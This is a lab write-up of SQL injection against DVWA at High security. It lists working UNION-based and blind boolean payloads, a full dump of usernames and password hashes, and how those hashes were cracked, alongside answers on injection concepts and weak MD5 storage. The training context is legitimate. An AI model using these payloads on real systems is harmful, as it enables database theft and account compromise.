# DVWA — SQL Injection (Security Level: High)

**Module:** DVWA → SQL Injection
**Security level:** High
**Goal:** Fully compromise the authentication database using both **UNION-based**
(non-blind) and **purely blind boolean-based** SQL injection, without relying on raw
database error messages.

> ⚠️ **Scope reminder:** Everything below was done inside a **local DVWA lab only**.
> These techniques must never be used against any external or live system.

---

## Table of contents

1. [Lab setup](#0-lab-setup)
2. [Stage 1 — Access mapping (reading the source)](#stage-1--access-mapping)
3. [Stage 2 — Confirm injectability](#stage-2--confirm-injectability)
4. [Stage 3 — Determine the column count](#stage-3--determine-the-column-count)
5. [Stage 4 — Identify the back end](#stage-4--identify-the-back-end)
6. [Stage 5 — Enumerate the schema](#stage-5--enumerate-the-schema)
7. [Stage 6 — Blind boolean extraction](#stage-6--blind-boolean-extraction)
8. [Stage 7 — Full extraction (UNION dump)](#stage-7--full-extraction)
9. [Stage 8 — Offline cracking](#stage-8--offline-cracking)
10. [Answers to the six questions](#answers-to-the-six-questions)
11. [Full query log (quick reference)](#appendix--full-query-log)

---

## 0. Lab setup

1. Start DVWA (XAMPP/Docker), log in (`admin` / `password`).
2. Go to **DVWA Security**, set the level to **High**, click **Submit**.
3. Open **SQL Injection** from the left menu.

At High, the page shows a link **"Click here to change your ID"** instead of a text box
on the page itself. Clicking it opens a small second window where you type the `User ID`.
That value is what we inject into.

> 📸 **Screenshot 1 — `screenshots/01-security-high.png`**
> DVWA with the security level set to **High** (the Security page showing "High").

---

## Stage 1 — Access mapping

Click **View Source** on the SQL Injection page (High). The relevant PHP is:

```php
// vulnerabilities/sqli/source/high.php
if( isset( $_SESSION[ 'id' ] ) ) {
    // Retrieve data
    $id = $_SESSION[ 'id' ];

    $query  = "SELECT first_name, last_name FROM users WHERE user_id = '$id' LIMIT 1;";
    $result = mysqli_query($GLOBALS["___mysqli_ston"], $query )
              or die( '<pre>Something went wrong.</pre>' );
    ...
}
```

And the separate input window:

```php
// vulnerabilities/sqli/session-input.php
$_SESSION[ 'id' ] = $_REQUEST[ 'id' ];
```

**How input reaches the query now**

- You type the ID into a **separate pop-up window** (`session-input.php`).
- That page stores the raw value in **`$_SESSION['id']`** — with **no sanitisation**.
- The main results page reads the value back from the **session** and drops it straight
  into the query, still wrapped in single quotes: `... WHERE user_id = '$id' LIMIT 1;`.

**How this differs from Low / Medium**

| | Low | Medium | High |
| --- | --- | --- | --- |
| Where input comes from | `GET` `id` on the **same** page | `POST` dropdown on the same page | a **separate pop-up**, stored in the **session** |
| Sanitisation | none | `mysqli_real_escape_string()` (quotes escaped) | **none**, but query ends in `LIMIT 1` |
| Errors shown | verbose MySQL errors | verbose MySQL errors | generic `Something went wrong.` (**errors hidden**) |

So two things changed that shape the attack:
1. The injection point is **decoupled** from the page that shows the result — I inject in
   one window and read the answer in another (the browser must carry the session cookie).
2. The query is padded with **`LIMIT 1`**, and database errors are **suppressed**, so I
   can't lean on error text — I have to comment the `LIMIT 1` away and rely on behaviour.

> 📸 **Screenshot 2 — `screenshots/02-view-source-high.png`**
> The **View Source** popup showing `high.php`.

---

## Stage 2 — Confirm injectability

All payloads below are typed into the **"User ID"** box of the pop-up window.

**(a) Quote probe**

```
'
```
→ Resulting query: `... WHERE user_id = ''' LIMIT 1;` → the quote is unbalanced, the
query breaks and the page returns **`Something went wrong.`** instead of a user record.
A single quote changing the response proves our input reaches the SQL **unquoted**.

**(b) Boolean confirmation (no error message needed)**

Always-true:
```
1' AND '1'='1
```
→ `... WHERE user_id = '1' AND '1'='1' LIMIT 1;` → returns **admin's** record.

Always-false:
```
1' AND '1'='2
```
→ `... WHERE user_id = '1' AND '1'='2' LIMIT 1;` → returns **no record**.

Same input field, two opposite behaviours (record vs. no record) driven purely by a
boolean condition → **confirmed injectable**, without ever reading a DB error.

> 📸 **Screenshot 3 — `screenshots/03-boolean-true-false.png`**
> Two shots (or one split image): `1' AND '1'='1` showing a record, and
> `1' AND '1'='2` showing nothing.

---

## Stage 3 — Determine the column count

Instead of guessing UNION column counts one by one, use **`ORDER BY`** and increase the
index until the query breaks. The highest index that still works = the number of columns.

```
1' ORDER BY 1 -- -
```
→ works (record returned).

```
1' ORDER BY 2 -- -
```
→ works (record returned).

```
1' ORDER BY 3 -- -
```
→ **`Something went wrong.`** — there is no 3rd column.

**Conclusion: the query returns exactly 2 columns** (`first_name`, `last_name`).

> Note on the comment: `-- -` is a `--` comment followed by a space and a dash. It
> removes the trailing `LIMIT 1;` so our injected logic isn't cut short.

---

## Stage 4 — Identify the back end

Now that we know there are 2 columns, UNION works. Pull the server facts into the two
visible fields (First name / Surname):

```
1' UNION SELECT @@version, database() -- -
```
→ First name = **MySQL/MariaDB version** (e.g. `10.4.x-MariaDB`), Surname = **`dvwa`**
(the current database).

A second, friendlier version string:

```
1' UNION SELECT user(), @@version_comment -- -
```
→ First name = current DB user (e.g. `root@localhost`), Surname = the server banner
(e.g. `mariadb.org binary distribution`).

**Findings**
- **DBMS:** MySQL / MariaDB
- **Version:** (whatever `@@version` printed on your box — screenshot it)
- **Current database:** `dvwa`

> 📸 **Screenshot 4 — `screenshots/04-backend-version.png`**
> The page showing the version and `dvwa` from the UNION above.

---

## Stage 5 — Enumerate the schema

Use `information_schema` so nothing is assumed from memory.

**Every table in the current database:**

```
1' UNION SELECT table_name, table_schema FROM information_schema.tables WHERE table_schema = database() -- -
```
→ returns the tables in `dvwa`: **`guestbook`** and **`users`**.

**Every column in the `users` table:**

```
1' UNION SELECT column_name, data_type FROM information_schema.columns WHERE table_schema = database() AND table_name = 'users' -- -
```
→ returns the columns, which include:
`user_id`, `first_name`, `last_name`, **`user`**, **`password`**, `avatar`,
`last_login`, `failed_login`.

So the interesting columns for authentication are **`user`** and **`password`**.

> 📸 **Screenshot 5 — `screenshots/05-schema-columns.png`**
> The column list for the `users` table.

---

## Stage 6 — Blind boolean extraction

Goal: extract a value using **only** true/false behaviour — no data and no error text in
the response. True = "admin's record is displayed", False = "nothing is displayed".
I extract the **length of the admin password hash**, then its **first character**, by
binary search.

### 6a. Length of the admin password hash

```
1' AND (SELECT LENGTH(password) FROM users WHERE user = 'admin') > 16 -- -
```
→ TRUE (record shown) → length > 16

```
1' AND (SELECT LENGTH(password) FROM users WHERE user = 'admin') > 48 -- -
```
→ FALSE (nothing) → length ≤ 48

```
1' AND (SELECT LENGTH(password) FROM users WHERE user = 'admin') > 32 -- -
```
→ FALSE → length ≤ 32

```
1' AND (SELECT LENGTH(password) FROM users WHERE user = 'admin') > 31 -- -
```
→ TRUE → length > 31

Combined with "≤ 32": **length = 32** → a 32-hex-character string → an **MD5** hash.

### 6b. First character of the admin hash

The hash is lower-case hex. I binary-search the ASCII code of character 1.

```
1' AND ASCII(SUBSTRING((SELECT password FROM users WHERE user='admin'),1,1)) > 64 -- -
```
→ FALSE → char ≤ ASCII 64 (so it's a digit `0–9`, not a letter `a–f`)

```
1' AND ASCII(SUBSTRING((SELECT password FROM users WHERE user='admin'),1,1)) > 52 -- -
```
→ TRUE → char > `4`

```
1' AND ASCII(SUBSTRING((SELECT password FROM users WHERE user='admin'),1,1)) > 53 -- -
```
→ FALSE → char ≤ `5`

Combined: ASCII = 53 → character **`5`**. (Confirm directly:)

```
1' AND SUBSTRING((SELECT password FROM users WHERE user='admin'),1,1) = '5' -- -
```
→ TRUE.

Repeating 6b for positions 2, 3, 4 … reconstructs the whole hash one character at a time.
Position 1 = `5`, which matches the full hash found in Stage 7
(`5f4dcc3b…`). This proves the data can be pulled out with **nothing but yes/no answers**.

> 📸 **Screenshot 6 (optional) — `screenshots/06-blind-boolean.png`**
> One TRUE and one FALSE result from the length search above.

---

## Stage 7 — Full extraction

With 2 columns confirmed and `LIMIT 1` commented out, dump every account in one shot:

```
1' UNION SELECT user, password FROM users -- -
```

This lists each **username** (First name column) with its **password hash** (Surname
column). For a friendlier dump that also labels the row:

```
1' UNION SELECT user, CONCAT(first_name,' ',last_name,' | ',password) FROM users -- -
```

**Extracted users and hashes (default DVWA data):**

| user_id | username | name | password hash (MD5) |
| ------- | -------- | ---- | ------------------- |
| 1 | `admin`   | admin admin      | `5f4dcc3b5aa765d61d8327deb882cf99` |
| 2 | `gordonb` | Gordon Brown     | `e99a18c428cb38d5f260853678922e03` |
| 3 | `1337`    | Hack Me          | `8d3533d75ae2c3966d7e0d4fcc69216b` |
| 4 | `pablo`   | Pablo Picasso    | `0d107d09f5bbe40cade3de5c71e9e9b7` |
| 5 | `smithy`  | Bob Smith        | `5f4dcc3b5aa765d61d8327deb882cf99` |

> 📸 **Screenshot 7 — `screenshots/07-union-dump.png`**
> The page showing all five usernames and hashes from the UNION dump.

---

## Stage 8 — Offline cracking

Paste the hashes into **https://crackstation.net** (unsalted MD5 lookup).

| username | hash | cracked plaintext | cracked easily? |
| -------- | ---- | ----------------- | --------------- |
| `admin`   | `5f4dcc3b5aa765d61d8327deb882cf99` | **`password`** | ✅ instant |
| `gordonb` | `e99a18c428cb38d5f260853678922e03` | **`abc123`**   | ✅ instant |
| `1337`    | `8d3533d75ae2c3966d7e0d4fcc69216b` | **`charley`**  | ✅ instant |
| `pablo`   | `0d107d09f5bbe40cade3de5c71e9e9b7` | **`letmein`**  | ✅ instant |
| `smithy`  | `5f4dcc3b5aa765d61d8327deb882cf99` | **`password`** | ✅ instant |

**Observations**
- All five crack **instantly** because they are common dictionary passwords stored as
  **unsalted MD5** — CrackStation simply looks them up in a precomputed table.
- `admin` and `smithy` share the **same hash** (`5f4dcc3b…`) — a dead giveaway that both
  use the same password (`password`) and that **no salt** is in use. With a salt, two
  equal passwords would produce two different hashes.
- None of them resisted cracking; there were no strong/unique passwords in the set.

> 📸 **Screenshot 8 — `screenshots/08-crackstation.png`**
> CrackStation showing at least two hashes resolved to their plaintext.

---

## Answers to the six questions

**1. Why does High security change where your input is sent, and why does that matter for how you attack it?**
At High, the ID is no longer typed on the results page. You enter it in a separate
pop-up (`session-input.php`) that stores it in `$_SESSION['id']`, and the results page
reads it back from the session. This decouples the injection point from the output, so
you can't just edit the visible URL/form on the results page — the attack has to go
through the separate input window while the browser carries the session cookie, and the
result appears on a different page. It's really "security through obscurity": the value
is still concatenated into the query **unsanitised**, so it's just as injectable; it's
only *less convenient* to reach, which matters mainly for automation (the tool must drive
two requests and keep the session).

**2. What is the difference between the comment styles `--` and `#` in SQL? Which one worked here, and why?**
Both start a single-line comment in MySQL/MariaDB. `--` is the SQL-standard comment but
MySQL requires it to be followed by **whitespace** (so we write `-- -`, i.e. dash-dash-
space-dash). `#` is MySQL-specific and needs no trailing space. The practical difference
shows up in URLs: `#` is the fragment marker in a URL and would be stripped unless encoded
as `%23`, whereas `-- -` travels fine. Here the payload goes into a **form field** (the
session-input box), not a raw URL, so both work; I used **`-- -`** throughout because it's
the most portable and reliably strips the trailing `LIMIT 1;`.

**3. What does `information_schema` give you access to, and why is it useful during injection?**
`information_schema` is a built-in, read-only metadata database that describes every other
database on the server — their tables, columns, data types, and privileges. During
injection it lets you **discover the schema at runtime** (e.g. that the current database
is `dvwa` and contains a `users` table with `user` and `password` columns) instead of
guessing names. That turns a blind poke into a targeted extraction.

**4. Why is UNION-based injection only possible once you know the exact column count?**
`UNION` glues the results of a second `SELECT` onto the first, and SQL requires **both
SELECTs to return the same number of columns** (with compatible types). If the counts
don't match, the database rejects the whole statement and you get nothing back. So you
must first learn that the original query returns **2** columns (via `ORDER BY`), and then
`UNION SELECT` exactly 2 values — no more, no less.

**5. Why did you need a blind technique at all in Stage 6, if UNION-based extraction was eventually possible in Stage 7?**
Because blind extraction is the fallback for when the app **doesn't reflect data back**.
High already suppresses error messages, and it's easy to imagine a slightly stricter page
that only says "user found / not found" without ever printing the fields — there UNION's
output would be invisible and useless. The boolean technique proves you can still recover
every bit of data using **only** the true/false difference in the page's behaviour, with
no data and no error text in the response. Stage 6 demonstrates that capability; Stage 7
is just the faster path available because this particular page happens to echo the result.

**6. What hashing algorithm does DVWA use for passwords, and what makes it weak?**
DVWA stores passwords as **unsalted MD5** (32 hex characters). It's weak for several
reasons: MD5 is a **fast** hash, so an attacker can try billions of guesses per second on
a GPU; there's **no salt**, so identical passwords produce identical hashes and the whole
set is vulnerable to **precomputed rainbow tables / lookup sites** like CrackStation; and
MD5 is cryptographically broken in general. Password storage should instead use a **slow,
salted** algorithm designed for the job — **bcrypt, scrypt, or Argon2**.

---

## Appendix — Full query log

Every payload used, in order (type each into the High-level **User ID** pop-up box):

| # | Payload (entered in the ID box) | What it revealed |
| - | ------------------------------- | ---------------- |
| 1 | `'` | Quote breaks the query → input is injectable (generic error). |
| 2 | `1' AND '1'='1` | Always-true → admin record shown (boolean TRUE baseline). |
| 3 | `1' AND '1'='2` | Always-false → no record (boolean FALSE baseline). |
| 4 | `1' ORDER BY 1 -- -` | 1 column exists. |
| 5 | `1' ORDER BY 2 -- -` | 2 columns exist. |
| 6 | `1' ORDER BY 3 -- -` | Error → no 3rd column ⇒ **2 columns total**. |
| 7 | `1' UNION SELECT @@version, database() -- -` | DBMS version + current DB (`dvwa`). |
| 8 | `1' UNION SELECT user(), @@version_comment -- -` | DB user + server banner. |
| 9 | `1' UNION SELECT table_name, table_schema FROM information_schema.tables WHERE table_schema = database() -- -` | Tables: `guestbook`, `users`. |
| 10 | `1' UNION SELECT column_name, data_type FROM information_schema.columns WHERE table_schema = database() AND table_name = 'users' -- -` | Columns incl. `user`, `password`. |
| 11 | `1' AND (SELECT LENGTH(password) FROM users WHERE user='admin') > 16 -- -` | Hash length > 16 (TRUE). |
| 12 | `1' AND (SELECT LENGTH(password) FROM users WHERE user='admin') > 48 -- -` | Hash length ≤ 48 (FALSE). |
| 13 | `1' AND (SELECT LENGTH(password) FROM users WHERE user='admin') > 32 -- -` | Hash length ≤ 32 (FALSE). |
| 14 | `1' AND (SELECT LENGTH(password) FROM users WHERE user='admin') > 31 -- -` | Hash length > 31 (TRUE) ⇒ **length = 32 (MD5)**. |
| 15 | `1' AND ASCII(SUBSTRING((SELECT password FROM users WHERE user='admin'),1,1)) > 64 -- -` | Char 1 ≤ ASCII 64 (a digit) (FALSE). |
| 16 | `1' AND ASCII(SUBSTRING((SELECT password FROM users WHERE user='admin'),1,1)) > 52 -- -` | Char 1 > '4' (TRUE). |
| 17 | `1' AND ASCII(SUBSTRING((SELECT password FROM users WHERE user='admin'),1,1)) > 53 -- -` | Char 1 ≤ '5' (FALSE) ⇒ **char 1 = '5'**. |
| 18 | `1' UNION SELECT user, password FROM users -- -` | **Full dump** of usernames + hashes. |

---

*Prepared for the Automated Software Testing lab — DVWA SQL Injection (High). Local lab only.*
